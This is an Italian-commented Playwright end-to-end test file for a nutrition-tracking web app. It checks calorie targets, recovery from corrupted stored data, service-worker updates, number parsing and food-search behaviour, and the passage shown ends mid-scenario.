// Prova end-to-end delle funzioni della 1.2 (obiettivo a mano, macro, nutrienti per pasto, anello, serie, riepilogo, misure, attività, domani, foto) e della 2.0 (numeri con la virgola):
// scenari indipendenti, ognuno col suo contesto e i suoi dati, lanciati a gruppi. `npm run e2e` la esegue dopo browser.cjs; con un argomento (`node e2e/upgrade.cjs macro`) parte solo lo scenario col quel nome.
const { BASE, launch, serveFiles } = require('./serve.cjs');

const results = [];
const check = name => (label, cond, extra = '') => { results.push(Boolean(cond)); console.log(`${cond ? 'OK  ' : 'FAIL'} [${name}] ${label}${extra !== '' ? `  -> ${extra}` : ''}`); };

const NOW = '2026-12-10T12:30:00';                         // giovedì: l'ora finta di ogni scenario (si cambia con `at`)
const dayKey = back => new Date(Date.UTC(2026, 11, 10 - back)).toISOString().slice(0, 10);
const PROFILE = { name: 'Ada', age: 30, sex: 'female', weightKg: 65, heightCm: 168, goal: 'maintain', activity: 'light', weeklyRateKg: 0.5, targetWeightKg: null };
let ids = 0;
const entry = (kcal, extra = {}) => ({ id: `e${++ids}`, foodId: 'pasta-cotta', name: 'Pasta', grams: 200, kcal, protein: 10, carbs: 40, fat: 5, ...extra });
const day = meals => ({ breakfast: [], lunch: [], dinner: [], snack: [], ...meals });
/** Riprova finché `test`, fatta da qui (i dati salvati, il database), risponde sì: al massimo 5 s. Nella pagina la stessa cosa la fa `until`. */
const soon = async test => { for (const end = Date.now() + 5000; !(await test()) && Date.now() < end;) await new Promise(done => setTimeout(done, 25)); };

/** Apre l'app con i dati `seed` ({ profile, logs, ... } come nello store) all'ora `at`; `storage` = un localStorage già fatto ({ chiave: busta }), al posto di `seed`. */
async function open(browser, { seed = {}, storage = null, at = NOW, hash = '', context = {}, profile = PROFILE, noIdb = false } = {}) {
  const ctx = await browser.newContext({ viewport: { width: 360, height: 780 }, locale: 'it-IT', timezoneId: 'Europe/Rome', serviceWorkers: 'block', acceptDownloads: true, ...context });
  await serveFiles(ctx);
  const page = await ctx.newPage();
  const errors = [], outside = [];
  ctx.on('request', request => { if (!/^(?:data|blob):/.test(request.url()) && !request.url().startsWith(BASE)) outside.push(request.url()); });
  page.on('pageerror', e => errors.push(e.message));
  page.on('console', m => { if (m.type() === 'error' && !/Failed to load resource|net::ERR/.test(m.text())) errors.push(m.text()); });
  await page.clock.install({ time: new Date(at) });
  if (noIdb) await page.addInitScript(() => Object.defineProperty(window, 'indexedDB', { value: undefined }));
  const KEYS = { customFoods: 'foods', labelPhotos: 'labels' };
  await page.addInitScript(data => {
    if (sessionStorage.getItem('seeded')) return;
    sessionStorage.setItem('seeded', '1');
    for (const [key, value] of Object.entries(data)) localStorage.setItem(key, JSON.stringify(value));
  }, storage ?? Object.fromEntries(Object.entries({ ...(profile ? { profile } : {}), ...seed }).map(([key, data]) => [`fitkia:v1:${KEYS[key] ?? key}`, { v: seed.v ?? 3, data }]).filter(([key]) => !key.endsWith(':v'))));
  await page.goto(BASE + hash);
  await page.waitForSelector(profile ? '#app-section' : '#onboarding-section', { state: 'visible' });
  const $ = s => page.locator(s), until = (test, arg) => page.waitForFunction(test, arg, { timeout: 5000 }).catch(() => {});
  return {
    ctx, page, errors, outside, $,
    text: async s => ((await $(s).textContent()) ?? '').replace(/\s+/g, ' ').trim(),
    stored: key => page.evaluate(k => JSON.parse(localStorage.getItem(`fitkia:v1:${k}`) ?? 'null')?.data ?? null, key),
    // Chiudere una finestra toglie la sua voce dalla cronologia un attimo dopo (sheetStack.js): si cambia pagina quando è successo, come fa chiunque tocchi con un dito.
    go: async h => {
      await page.waitForFunction(() => document.querySelector('dialog[open]') !== null || history.state?.sheet !== true, null, { timeout: 2000 }).catch(() => {});
      await page.evaluate(x => { location.hash = x; }, h);
      // «hashchange» arriva dopo: con il computer carico la pagina vecchia può restare più di un attimo. Si aspetta quella giusta, non un tempo fisso.
      await page.waitForSelector(`[data-view="${h.replace(/^#/, '').split('/')[0]}"]`, { state: 'visible', timeout: 5000 }); await page.waitForTimeout(60);
    },
    isOpen: s => $(s).evaluate(d => d.open),
    // Al posto di un'attesa fissa: ciò che di solito arriva in 30 ms, con il computer carico può metterne 500. Se non arriva affatto lo dice il controllo che segue.
    until,
    settled: () => until(() => (document.querySelector('dialog[open]') !== null) === (history.state?.sheet === true)),      // dopo un «indietro»: la finestra si è chiusa, o la sua voce è di nuovo nella cronologia
    noOverflow: () => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth),
  };
}

/** Eseguita nella pagina: che cosa non sta al suo posto (nella finestra aperta, se ce n'è una). Pagina più larga dello schermo, testi più larghi del loro riquadro, comandi fuori dalla
 *  riga, numeri separati dalla loro unità («63,7» a capo «kg»). Ciò che scorre o si tronca di proposito non conta.
 *  Il carattere è quello del computer che fa girare le prove: su GitHub è DejaVu Sans, circa il 15% più largo di quelli dei telefoni. I controlli devono reggere anche lì. */
const layoutIssues = () => {
  const issues = new Set(), root = document.querySelector('dialog[open]') ?? document.body;
  const say = (what, el) => issues.add(`${what}: «${el.textContent.trim().replace(/\s+/g, ' ').slice(0, 40)}»`);
  if (document.documentElement.scrollWidth > window.innerWidth) issues.add(`pagina larga ${document.documentElement.scrollWidth} px`);
  for (const el of root.querySelectorAll('*')) {
    if (!el.offsetParent || el.closest('.sr-only, svg') || ![...el.childNodes].some(node => node.nodeType === 3 && node.textContent.trim())) continue;
    let clipped = false;
    for (let box = el; box && box !== root; box = box.parentElement) clipped ||= getComputedStyle(box).overflowX !== 'visible';
    if (!clipped && getComputedStyle(el).display !== 'inline' && el.scrollWidth > el.clientWidth + 1) say('esce dal suo riquadro', el);
    if (/^[−+]?[\d.,]+\s?(?:g|kg|kcal|ml|cm|L|%)$/.test(el.textContent.trim())) {
      const range = document.createRange(); range.selectNodeContents(el);
      const tops = [...range.getClientRects()].map(rect => rect.top);
      if (Math.max(...tops) - Math.min(...tops) > parseFloat(getComputedStyle(el).fontSize)) say('numero spezzato', el);
    }
  }
  // Anche ciò che non è testo (un pulsante con la sola icona) resta dentro la sua riga o la sua scheda.
  for (const row of root.querySelectorAll('li, .card')) for (const el of row.querySelectorAll('button, input, a')) {
    if (row.offsetParent && el.offsetParent && el.getBoundingClientRect().right > row.getBoundingClientRect().right + 1 && !el.closest('.overflow-x-auto')) say('un comando esce dalla riga', row);
  }
  // Con il testo normale l'etichetta di un pulsante sta su una riga (con il testo grande può andare a capo).
  if (!document.documentElement.dataset.text) for (const el of root.querySelectorAll('.btn-soft, .btn-primary, .chip, .pill-add')) {
    if (!el.offsetParent || el.closest('.sr-only')) continue;
    const range = document.createRange(); range.selectNodeContents(el);
    const tops = [...range.getClientRects()].filter(rect => rect.width > 1).map(rect => rect.top + rect.height / 2);
    if (tops.length > 0 && Math.max(...tops) - Math.min(...tops) > parseFloat(getComputedStyle(el).fontSize)) say('etichetta su due righe', el);
  }
  // Un campo, un pulsante o una barra di scelte con un suo fondo si stacca da quello che ha dietro: o il fondo è diverso, o c'è un bordo. I fondi semitrasparenti si sommano.
  const fill = el => { const [r, g, b, alpha = 1] = getComputedStyle(el).backgroundColor.match(/[\d.]+/g).map(Number); return { rgb: [r, g, b], alpha }; };
  const over = (top, rgb) => rgb.map((n, i) => top.rgb[i] * top.alpha + n * (1 - top.alpha));
  const behind = el => { if (!el) return [255, 255, 255]; const own = fill(el); return own.alpha >= 1 ? own.rgb : over(own, behind(el.parentElement)); };
  const light = rgb => rgb.map(n => n / 255).map(n => (n <= .04045 ? n / 12.92 : ((n + .055) / 1.055) ** 2.4)).reduce((sum, n, i) => sum + n * [.2126, .7152, .0722][i], .05);
  for (const el of root.querySelectorAll('button, input, select, textarea, a, [role="group"], [role="radiogroup"]')) {
    const own = fill(el), style = getComputedStyle(el);
    if (!el.offsetParent || el.closest('.sr-only') || own.alpha < .1 || style.boxShadow !== 'none' || parseFloat(style.borderTopWidth) > 0) continue;
    const under = behind(el.parentElement), [a, b] = [light(over(own, under)), light(under)];
    if (Math.max(a, b) / Math.min(a, b) < 1.04) say('si confonde con lo sfondo', el.matches('input') ? el.parentElement : el);
  }
  // Dentro una frase «420 kcal» e «Fatto ✓» non si dividono andando a capo. I caratteri si guardano blocco per blocco: numero e unità possono stare in elementi diversi.
  const blocks = new Map(), walk = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
  for (let node = walk.nextNode(); node; node = walk.nextNode()) {
    let block = node.parentElement;
    if (!block.offsetParent || block.closest('.sr-only, svg, select, script, style')) continue;
    while (getComputedStyle(block).display === 'inline') block = block.parentElement;
    if (!blocks.has(block)) blocks.set(block, []);
    for (let i = 0; i < node.data.length; i++) blocks.get(block).push([node, i]);
  }
  const box = ([node, i]) => { const range = document.createRange(); range.setStart(node, i); range.setEnd(node, i + 1); return range.getBoundingClientRect(); };
  for (const chars of blocks.values()) {
    const text = chars.map(([node, i]) => node.data[i]).join('');
    for (const match of text.matchAll(/(?:\d(\s+)(?:kcal|kg|g|ml|L|cm|min|%)|\p{L}(\s+)[✓→])(?![\p{L}\d])/gu)) {
      if (/^[−+]?[\d.,]+\s+\p{L}+$/u.test(text.trim())) continue;   // una cifra da sola con l'unità sotto (accanto all'anello, con il testo più grande) si legge bene
      const digit = box(chars[match.index]), unit = box(chars[match.index + 1 + (match[1] ?? match[2]).length]);
      if (digit.width > 0 && unit.width > 0 && unit.top >= digit.bottom - 2) issues.add(`unità o segno a capo da solo: «${text.slice(Math.max(0, match.index - 24), match.index + 10).replace(/\s+/g, ' ').trim()}»`);
    }
  }
  return [...issues];
};

const scenarios = {
  async target({ start, ok }) {
    const a = await start({ hash: '#settings/goal', seed: { profile: { ...PROFILE, adaptiveTdee: { on: true, kcal: 2100, updatedAt: dayKey(1) } } } });
    const mk = part => `#settings-manual-kcal [data-mk=${part}]`;
    const input = a.$('#settings-manual-kcal input');
    await input.fill('1.200'); await input.press('Enter');
    ok('sotto il metabolismo basale non salva e spiega il minimo', /minimo è 1\.389 kcal/.test(await a.text('#settings-manual-kcal [data-error-for]')) && !(await a.stored('profile')).manualKcal);
    await input.fill('1.700'); await input.press('Enter');
    ok('1.700 si salva, l\'adattivo si spegne e lo dice', (await a.stored('profile')).manualKcal === 1700 && !(await a.$('#adaptive-tdee-on').isChecked()) && /adattivo si è spento/.test(await a.text(mk('status'))));
    ok('si leggono tutti e due i valori', (await a.text(mk('compare'))) === 'Calcolato 1.910 · Tuo 1.700', await a.text(mk('compare')));
    await a.go('#home');
    ok('la Home usa 1.700', (await a.text('#kcal-goal')) === '1.700');
    await a.go('#settings/goal');
    await a.$('#adaptive-tdee-on').click();
    ok('riaccendendo l\'adattivo l\'obiettivo a mano sparisce e torna il suo valore', !('manualKcal' in (await a.stored('profile'))) && /2\.100 kcal/.test(await a.text('#goal-current')) && /Ho tolto/.test(await a.text('#adaptive-tdee-notice')));
    await input.fill('1700'); await input.press('Enter');
    await a.$(mk('reset')).click();
    ok('«Torna al calcolato»', !('manualKcal' in (await a.stored('profile'))) && (await a.text(mk('compare'))) === '');
    ok('nessun overflow a 360 px', await a.noOverflow());
  },

  // L'app si apre sempre: con dati rovinati sul disco parte lo stesso, e se un file non arriva la pagina non resta bianca.
  async avvio({ browser, start, ok }) {
    const KEYS = ['logs', 'habits', 'foods', 'favorites', 'meta', 'journal', 'labels', 'streak', 'measures', 'exercises', 'plans'];
    const JUNK = ['non è JSON', '{"v":3}', '{"v":3,"data":null}', '{"v":3,"data":7}', '{"v":3,"data":"x"}', '{"v":3,"data":[null,1,"x",{}]}', '{"v":3,"data":{"2026-12-10":null,"x":5,"weight":"no","water":[]}}', '{"v":99,"data":{}}', '[]'];
    const broken = [];
    const a = await start({});
    for (const junk of JUNK) {
      await a.page.evaluate(([keys, value]) => keys.forEach(key => localStorage.setItem(`fitkia:v1:${key}`, value)), [KEYS, junk]);
      for (const hash of ['', '#diary', '#progress', '#settings/data']) {
        await a.page.goto(`${BASE}?${Math.random()}${hash}`); await a.page.waitForTimeout(60);      // l'indirizzo cambia: la pagina si ricarica davvero
        if (a.errors.length > 0 || !(await a.$('#app-section').isVisible())) { broken.push(`${hash || 'home'} con ${junk}: ${a.errors.join(' | ')}`); a.errors.length = 0; }
      }
    }
    ok('dati rovinati sul disco: l\'app si apre lo stesso, in ogni pagina', broken.length === 0, broken.slice(0, 3).join('\n'));
    const ctx = await browser.newContext({ viewport: { width: 360, height: 780 }, serviceWorkers: 'block', reducedMotion: 'reduce' });
    await serveFiles(ctx);
    await ctx.route('**/src/store.js', route => route.abort());
    const page = await ctx.newPage();
    await page.goto(BASE);
    ok('un file che non arriva: l\'aiuto non lampeggia mentre l\'app si apre', !(await page.locator('#boot-help').evaluate(el => getComputedStyle(el).visibility === 'visible')));
    await page.waitForFunction(() => /al loro posto/.test(document.getElementById('boot-help').innerText), null, { timeout: 8000 });
    ok('dopo qualche secondo la pagina spiega che cosa fare, non resta bianca', /dati sono al loro posto.*Ricarica/s.test(await page.locator('#boot-help').innerText()), await page.locator('#boot-help').innerText());
    await ctx.unroute('**/src/store.js');
    await page.locator('#boot-help a').click();
    await page.waitForSelector('#onboarding-section', { state: 'visible' });
    ok('«Ricarica» riapre l\'app e l\'aiuto sparisce', (await page.locator('#boot-help').count()) === 0);
    await ctx.close();
  },

  // Un server vero su un'origine sicura (fitkia.localhost): qui il service worker c'è, e si prova il passaggio da una versione all'altra.
  async versione({ ok }) {
    const http = require('http');
    const fs = require('fs');
    const path = require('path');
    const { root, TYPES } = require('./serve.cjs');
    let release = 'a', offline = false;
    const server = http.createServer((req, res) => {
      if (offline) return req.socket.destroy();
      const rel = decodeURIComponent(new URL(req.url, 'http://x').pathname).replace(/^\/+/, '') || 'index.html';
      const file = path.join(root, rel);
      if (!file.startsWith(root + path.sep) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) { res.writeHead(404); return res.end(); }
      let body = fs.readFileSync(file);
      if (rel === 'sw.js') body = String(body).replace(/const VERSION = '([^']+)'/, `const VERSION = '$1-${release}'`);
      if (rel === 'index.html') body = String(body).replace('<html lang="it">', `<html lang="it" data-release="${release}">`);
      if (rel === 'src/data/foods-it.tsv') body = '';       // 6 MB che qui non servono
      res.writeHead(200, { 'content-type': TYPES[path.extname(file)] || 'application/octet-stream' });
      res.end(body);
    });
    await new Promise(done => server.listen(0, '127.0.0.1', done));
    const url = `http://fitkia.localhost:${server.address().port}/`;
    const own = await launch();
    try {
      const ctx = await own.newContext({ viewport: { width: 360, height: 780 }, locale: 'it-IT' });
      await ctx.addInitScript(profile => localStorage.setItem('fitkia:v1:profile', JSON.stringify({ v: 5, data: profile })), PROFILE);
      const page = await ctx.newPage();
      const errors = [];
      let loads = 0;
      page.on('pageerror', error => errors.push(error.message));
      page.on('load', () => loads++);
      const releaseOf = target => target.evaluate(() => document.documentElement.dataset.release);
      const caches = target => target.evaluate(() => caches.keys());
      const activated = target => target.evaluate(() => navigator.serviceWorker.ready.then(({ active }) => active.state === 'activated' || new Promise(done => active.addEventListener('statechange', () => done(true)))));
      await page.goto(url); await activated(page);
      await page.reload(); await page.waitForSelector('#streak-badge');
      ok('prima visita: installata, nessun avviso', (await page.evaluate(() => Boolean(navigator.serviceWorker.controller))) && !(await page.locator('#notice').isVisible()));
      const second = await ctx.newPage();                   // la stessa app aperta anche in un'altra finestra
      await second.goto(url); await second.waitForSelector('#streak-badge');

      release = 'b'; await page.bringToFront();
      // La card sta in cima alla Home: comparendo mentre la si guarda sposterebbe tutto il resto sotto il dito. Aspetta che la si riapra.
      const reopenHome = async () => {
        await page.locator('[data-nav=diary]').click(); await page.waitForSelector('[data-view=diary]', { state: 'visible' });
        await page.locator('[data-nav=home]').click(); await page.waitForSelector('#notice [data-notice=update]');
      };
      await page.evaluate(() => navigator.serviceWorker.getRegistration().then(registration => registration.update()));
      await soon(() => page.evaluate(() => navigator.serviceWorker.getRegistration().then(({ waiting }) => Boolean(waiting))));
      await page.waitForTimeout(200);
      ok('una versione nuova pronta non sposta la Home mentre la si guarda', !(await page.locator('#notice').isVisible()));
      await reopenHome();
      ok('una versione nuova si propone in Home, senza ricaricare niente', (await releaseOf(page)) === 'a' && /versione nuova.*Aggiorna ora.*Più tardi/s.test(await page.locator('#notice').innerText()), await page.locator('#notice').innerText());
      await page.reload(); await page.waitForSelector('#streak-badge'); await page.waitForTimeout(200);
      ok('nemmeno appena aperta l\'app', !(await page.locator('#notice').isVisible()));
      await reopenHome();
      ok('finché aspetta, la pagina resta tutta alla versione di prima', (await releaseOf(page)) === 'a' && (await caches(page)).length === 2, String(await caches(page)));
      await page.locator('#notice [data-notice=later]').click();
      ok('«Più tardi» toglie l\'avviso', !(await page.locator('#notice').isVisible()));
      await page.reload(); await page.waitForSelector('#streak-badge'); await reopenHome();
      loads = 0;
      await page.locator('#notice [data-notice=update]').click();
      await page.waitForFunction(() => document.documentElement.dataset.release === 'b');
      await page.waitForSelector('#streak-badge'); await page.waitForTimeout(300);
      ok('«Aggiorna ora»: una ricarica sola, versione nuova, avviso sparito', loads === 1 && !(await page.locator('#notice').isVisible()), `ricariche: ${loads}`);
      ok('resta solo la cache della versione nuova, e il profilo c\'è ancora', (await caches(page)).join().endsWith('-b') && (await caches(page)).length === 1 && (await page.locator('#app-section').isVisible()), String(await caches(page)));
      ok('l\'altra finestra non si ricarica sotto gli occhi', (await releaseOf(second)) === 'a');
      await second.evaluate(() => { Object.defineProperty(document, 'hidden', { value: true, configurable: true }); document.dispatchEvent(new Event('visibilitychange')); });
      await second.waitForFunction(() => document.documentElement.dataset.release === 'b', null, { timeout: 5000 });
      ok('si aggiorna quando passa in secondo piano', true);
      offline = true;
      await page.reload(); await page.waitForSelector('#streak-badge');
      ok('senza rete si apre la versione nuova', (await releaseOf(page)) === 'b');
      ok('nessun errore', errors.length === 0, errors.join(' | '));
    } finally {
      await own.close();
      server.closeAllConnections?.(); server.close();
    }
  },

  // I numeri si battono sulla tastiera, non con fill(): un <input type="number"> in un browser in inglese buttava via la virgola («72,5» -> 725) e leggeva «1.200» come 1,2.
  async numeri({ start, ok }) {
    for (const locale of ['it-IT', 'en-US']) {
      const a = await start({ context: { locale } });
      const type = async (selector, text) => { await a.$(selector).click(); await a.page.keyboard.press('Control+A'); await a.page.keyboard.type(text); };
      await a.go('#progress');
      await type('#weight-form [name=weightKg]', '64,5'); await a.page.keyboard.press('Enter');
      ok(`${locale}: peso «64,5» -> 64,5 kg`, (await a.stored('habits')).weight.at(-1)?.kg === 64.5, JSON.stringify((await a.stored('habits')).weight));
      await a.go('#home');
      await a.$('[data-meal-id=lunch]').click(); await a.$('#quick-add-open').click();
      await type('#quick-form [name=kcal]', '1.200'); await type('#quick-form [name=protein]', '12,5'); await a.page.keyboard.press('Enter');
      const [quick] = Object.values(await a.stored('logs'))[0].lunch;
      ok(`${locale}: «Solo calorie» 1.200 e 12,5 g`, quick.kcal === 1200 && quick.protein === 12.5, JSON.stringify(quick));
      ok(`${locale}: la barra del pasto scrive 1.200 kcal`, (await a.text('#food-meal-bar-kcal')) === '1.200 kcal', await a.text('#food-meal-bar-kcal'));
    }
  },

  // Già usati in cima (anche un prodotto di marca), di che peso si parla, e scrivendo in fretta una ricerca sola nel dizionario grande.
  async ricerca({ start, ok }) {
    const off = entry(95, { foodId: 'off-5201054017432', name: 'Yogurt greco 0% (Fage)', grams: 170, protein: 17.5, carbs: 5.1, fat: 0 });
    const turkey = entry(156, { foodId: 'petto-tacchino', name: 'Petto di tacchino', grams: 150, protein: 36, carbs: 0, fat: 1.5 });
    const mine = { id: 'mio-poke', name: 'Poke della pausa', custom: true, per100g: { kcal: 120, protein: 7, carbs: 15, fat: 3 } };
    const a = await start({ seed: { customFoods: [mine], logs: { [dayKey(1)]: day({ lunch: [turkey], snack: [off] }) } } });
    await a.page.evaluate(() => {
      window.searches = [];
      const post = Worker.prototype.postMessage;
      // Con `window.held` a una lista, le domande al dizionario grande aspettano lì: così le marche arrivano quando vuole la prova.
      Worker.prototype.postMessage = function (message, ...rest) {
        if (message?.type === 'search') window.searches.push(message.query);
        if (window.held) return window.held.push(() => post.call(this, message, ...rest));
        return post.call(this, message, ...rest);
      };
    });
    await a.$('[data-meal-id=lunch]').click();
    const search = a.$('#food-search');
    const row = i => a.text(`#food-results li:nth-child(${i})`);
    await search.fill('yogurt greco');
    await a.page.waitForFunction(() => document.querySelectorAll('#food-results [data-section=brand]').length === 1, null, { timeout: 20000 });
    ok('«Già usati» è la prima sezione, con il prodotto di marca registrato ieri e la sua porzione', (await row(1)) === 'Già usati' && /^Yogurt greco 0% \(Fage\) 170 g · 95 kcal/.test(await row(2)), `${await row(1)} / ${await row(2)}`);
    ok('sotto, prima gli alimenti comuni e poi i prodotti di marca, senza ripetere il già usato', (await a.$('#food-results [data-section]').evaluateAll(all => all.map(x => x.textContent).join('|'))) === 'Già usati|Alimenti comuni|Prodotti di marca'
      && (await a.$('#food-results [data-food-id="off-5201054017432"]').count()) === 1);
    await search.fill('p');
    const common = await a.$('#food-results [data-food-id]').count();
    ok('una lettera sola non disegna centinaia di righe, e il tuo alimento c\'è', common <= 130 && (await a.$('#food-results [data-food-id=mio-poke]').count()) === 1, `${common} righe`);
    await search.fill('pane');
    await a.$('#food-results [data-food-id]').first().evaluate(row => { row.toccata = true; });
    await a.page.waitForFunction(() => document.querySelectorAll('#food-results [data-section=brand]').length === 1);
    ok('quando arrivano i prodotti di marca le righe già lette non si ridisegnano (un tocco in corso non si perde)', await a.$('#food-results [data-food-id]').first().evaluate(row => row.toccata === true));
    await search.fill('tacchino');
    ok('la riga dice che il petto di tacchino si pesa a crudo', /Petto di tacchino 150 g · 156 kcal · a crudo/.test(await row(2)), await row(2));
    await a.$('#food-results [data-food-id=petto-tacchino]').click();
    ok('e accanto ai grammi pure', (await a.text('#food-state')) === 'Peso a crudo, prima della cottura.', await a.text('#food-state'));
    await a.$('#food-picker-close').click();
    await search.fill('pasta');
    ok('un gruppo dice il tipo che il «+» aggiunge', /^Pasta · Cruda/.test(await a.text('#food-results [data-food-id=gruppo-pasta]')), await a.text('#food-results [data-food-id=gruppo-pasta]'));
    await a.$('#food-results [data-food-id=gruppo-pasta]').click();
    await a.$('#food-variants label', { hasText: 'Cotta' }).filter({ hasText: /^Cotta$/ }).click();
    ok('cambiando tipo cambia la frase', (await a.text('#food-state')) === 'Peso da cotto, dopo la cottura.', await a.text('#food-state'));
    await a.$('#food-picker-close').click();
    // L'orologio della pagina fermo, e avanti a passi: «in fretta» e «dopo 400 ms» valgono anche su un computer carico.
    const freeze = async () => a.page.clock.pauseAt(await a.page.evaluate(() => Date.now()) + 1000);
    await search.fill(''); await freeze(); await a.page.evaluate(() => { window.searches.length = 0; });
    for (const letter of 'mozzarella') { await search.press(letter); await a.page.clock.runFor(40); }
    await a.page.clock.resume();
    await a.page.waitForFunction(() => document.querySelectorAll('#food-results [data-section=brand]').length === 1 && /mozzarella/i.test(document.querySelector('#food-results').textContent), null, { timeout: 20000 });
    await a.page.waitForTimeout(300);
    const asked = await a.page.evaluate(() => window.searches);
    ok('scrivendo dieci lettere in fretta il dizionario grande si cerca una volta sola', asked.length === 1 && asked[0] === 'mozzarella', JSON.stringify(asked));
    ok('nessun overflow a 360 px', await a.noOverflow());
    // Le righe lontane non si disegnano, ma tengono il loro posto: se fosse un altro, scorrendo, quella che entra cambierebbe altezza e quelle sotto salterebbero (Safari e Firefox la disegnano quando è già in vista).
    const places = [];
    for (const size of ['', 'xlarge']) {
      await a.page.evaluate(x => { document.documentElement.dataset.text = x; document.querySelector('#food-scroll').scrollTop = 0; }, size);
      await search.fill(''); await search.fill('p'); await a.page.waitForFunction(() => document.querySelectorAll('#food-results [data-section=brand]').length === 1);
      const heights = () => a.$('#food-results [data-section=brand]').evaluate(title => [title, title.previousElementSibling].map(li => Math.round(li.getBoundingClientRect().height)));
      const far = await heights();
      await a.$('#food-results [data-section=brand]').evaluate(title => title.scrollIntoView({ block: 'center' }));
      await a.page.waitForFunction(() => document.querySelector('#food-results [data-section=brand]').previousElementSibling.querySelector('button').checkVisibility({ contentVisibilityAuto: true }));
      const near = await heights();
      places.push(...['titolo', 'riga'].map((what, i) => ({ text: `${what}${size && ' con il testo più grande'} ${far[i]} → ${near[i]} px`, same: Math.abs(far[i] - near[i]) <= 1 })));
    }
    await a.page.evaluate(() => { delete document.documentElement.dataset.text; });
    ok('scorrendo i risultati niente salta: una riga lontana occupa lo stesso posto di quando si vede', places.every(place => place.same), places.map(place => place.text).join(', '));
    // Il foglio sta fermo sotto il dito: a ogni fotogramma, e subito dopo ogni cambio dell'elenco, si guarda dov'è il campo, che cosa c'è al posto della prima riga se si è appena spostata, e quando compare «Crea…».
    await search.fill(''); await a.page.waitForTimeout(400);   // passata la pausa di settle(): si comincia con l'elenco che prende i tocchi
    await a.page.evaluate(() => {
      const el = selector => document.querySelector(selector);
      window.seen = { tops: new Set(), early: 0, wrong: new Set() };
      let before = null;
      const look = () => {
        if (el('#food-search').value === '') return;
        window.seen.tops.add(Math.round(el('#food-search').getBoundingClientRect().top));
        if (el('#custom-food-offer').offsetParent && /Cerco/.test(el('#food-results').textContent + el('#food-big-note').textContent)) window.seen.early++;
        const row = el('#food-results [data-food-id]'), now = row && { id: row.dataset.foodId, box: row.getBoundingClientRect() };
        if (before && now && before.id === now.id && Math.abs(before.box.top - now.box.top) > 4) for (const part of [.1, .5, .9]) {
          const hit = document.elementFromPoint(before.box.left + 40, before.box.top + before.box.height * part)?.closest('button');
          if (hit && hit !== row) window.seen.wrong.add(hit.textContent.trim().replace(/\s+/g, ' ').slice(0, 30));
        }
        before = now;
      };
      const frame = () => { window.looking = requestAnimationFrame(frame); look(); };
      frame();
      window.changes = new MutationObserver(look); window.changes.observe(el('#food-results'), { childList: true });
    });
    const brands = () => a.page.waitForFunction(() => document.querySelector('#food-brands').offsetParent !== null && document.querySelectorAll('#food-results [data-section=brand]').length === 1);
    await search.pressSequentially('mela', { delay: 60 }); await brands();
    await search.fill('yogurt greco'); await brands(); await search.fill('zzzz'); await a.page.waitForSelector('#empty-search-actions', { state: 'visible' });
    const seen = await a.page.evaluate(() => { cancelAnimationFrame(window.looking); window.changes.disconnect(); return { tops: [...window.seen.tops], early: window.seen.early, wrong: [...window.seen.wrong] }; });
    ok('scrivendo, e mentre arrivano le marche, il campo resta dov\'è', seen.tops.length === 1, `a ${seen.tops.join(', ')} px`);
    ok('quando le marche spingono giù l\'elenco, il dito già in arrivo non prende un\'altra cosa', seen.wrong.length === 0, seen.wrong.join(' | '));
    ok('«Crea…» compare a ricerca finita, non mentre si cerca ancora', seen.early === 0, `${seen.early} fotogrammi`);
    // Un tocco già cominciato quando arrivano le marche: l'elenco aspetta che il dito si alzi.
    await search.fill(''); await a.page.waitForTimeout(400); await a.page.evaluate(() => { window.held = []; });
    await search.fill('mela'); await a.page.waitForFunction(() => /^Mela/.test(document.querySelector('#food-results [data-food-id]')?.textContent.trim()) && window.held.length > 0);
    const plus = await a.$('#food-results [data-quick-add-id]').first().boundingBox();
    await a.page.mouse.move(plus.x + plus.width / 2, plus.y + plus.height / 2); await a.page.mouse.down();
    await a.page.evaluate(() => { const held = window.held; window.held = null; held.forEach(ask => ask()); }); await a.page.waitForTimeout(500);
    await a.page.mouse.up(); await a.page.waitForTimeout(40);
    ok('un tocco cominciato prima che arrivino le marche vale per la riga sotto il dito', /^Mela aggiunt/.test(await a.text('#food-undo')), await a.text('#food-undo'));
    await brands(); ok('e quando il dito si alza le marche arrivano', await a.$('#food-brands button').first().isVisible());
    // Un testo che qui non trova niente: per un attimo si vede ancora la ricerca di prima. Chi la sta toccando tocca quella, e il dito in arrivo non prende ciò che la sostituisce.
    const pressWhileTyping = async (text, selector) => {
      await freeze(); await search.fill(text);
      const box = await a.$(selector).first().boundingBox();
      await a.page.mouse.move(box.x + 40, box.y + box.height / 2); await a.page.mouse.down(); await a.page.clock.runFor(400);
      await a.page.mouse.up(); await a.page.clock.runFor(100); await a.page.clock.resume();
    };
    await pressWhileTyping('melaqqq', '#food-results [data-food-id]');
    const opened = await a.$('#food-picker').isVisible() && await a.text('#food-selected');
    ok('scrivendo altro, un tocco già cominciato su una riga apre quella riga', opened === 'Mela', String(opened));
    if (opened) await a.$('#food-picker-close').click();
    await search.fill('xqzwv'); await a.page.locator('#custom-food-offer', { hasText: 'xqzwv' }).waitFor({ state: 'visible' });
    await pressWhileTyping('Barretta di Chiara', '#custom-food-offer');
    const typed = await a.$('#food-custom-view').isVisible() && await a.$('#custom-food-form [name=name]').inputValue();
    ok('e su «Crea un alimento tuo» apre il modulo, con il nome appena scritto', typed === 'Barretta di Chiara', String(typed));
    if (typed) await a.page.keyboard.press('Escape');
    await search.fill('mela'); await brands(); await a.page.waitForTimeout(400); await freeze();
    await a.page.evaluate(() => {
      const list = document.querySelector('#food-results'), offer = document.querySelector('#custom-food-offer'), { left, top } = list.querySelector('[data-food-id]').getBoundingClientRect();
      window.under = () => document.elementFromPoint(left + 40, top + 30)?.closest('button')?.textContent.trim().replace(/\s+/g, ' ').slice(0, 24) ?? 'niente';
      window.said = []; window.changes = new MutationObserver(() => window.said.push({ text: `${list.textContent.trim().slice(0, 16)}${offer.offsetParent ? ' + Crea' : ''}`, under: window.under() }));
      window.changes.observe(list, { childList: true });
    });
    await search.fill('mozarella'); await a.page.clock.runFor(200); await a.page.waitForFunction(() => document.querySelector('#food-suggest').offsetParent);
    const landed = await a.page.evaluate(() => window.said.at(-1).under); await a.page.clock.resume(); await a.page.waitForTimeout(400);
    ok('quando l\'elenco cambia da solo, il dito già in arrivo non prende la riga nuova', landed === 'niente' && (await a.page.evaluate(() => window.under())) !== 'niente', landed);
    await a.page.evaluate(() => { window.said.length = 0; }); await search.fill('activvia');
